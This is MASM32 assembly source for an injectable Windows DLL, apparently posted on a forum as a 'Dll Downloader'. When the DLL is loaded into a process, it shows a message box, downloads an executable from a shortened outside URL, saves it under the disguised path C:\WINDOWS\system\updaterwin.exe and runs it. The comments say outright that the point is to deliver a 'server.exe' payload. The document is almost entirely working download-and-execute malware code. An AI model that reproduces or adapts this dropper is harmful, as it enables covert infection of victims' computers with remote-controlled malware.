;When we inject the dll the server.exe is downloaded and then executed.
;This source code has long had it saved on my computer and i deleted some code that does not work.
;Basically this is the source code, if you have any error (because i clean code) to compile ..
;i will download masm32 + radasm to correct it.

;Code:
	 include \masm32\include\masm32rt.inc
	 include \masm32\include\urlmon.inc
	 includelib \masm32\lib\urlmon.lib

	  TCaoz proto
	  
	  SetThread				PROTO :DWORD
	  FindWindowX				PROTO
	  CheckHotkey				PROTO	:BYTE
	  CheckHotkey2				PROTO	:BYTE
	  
.DATA
	Titulo	db		"Dll Downloader - C4oz",0
	Mensaje	db		"This is a MsgBox that appears when the DLL is inyected!",0
	 
	urlF  db "http://ahb.me/1k5n",0 ;The link of the server.exe
	fileF db "C:\WINDOWS\system\updaterwin.exe",0 ;Patch where the server.exe will be downloader

	open db "open",0
	 
	 .DATA?
	 hWnd				DWORD	?
	 
.data?
	 
.CODE
;ллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллл
Start PROC  instance:DWORD, reason:DWORD, unused:DWORD 
	
	.IF (reason == DLL_PROCESS_ATTACH)
		mov eax,TRUE
		pushad
		invoke MessageBox, NULL, addr Mensaje, addr Titulo, MB_OK
		
		invoke SetThread, addr TCaoz
		
		popad
	.ENDIF
	
	ret

Start ENDP

TCaoz proc
	
		invoke URLDownloadToFile, 0, addr urlF, addr fileF, 0, 0
		invoke ShellExecute, 0, addr open, addr fileF, 0, 0, SW_SHOWNORMAL
	ret

TCaoz endp
;ллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллллл

END Start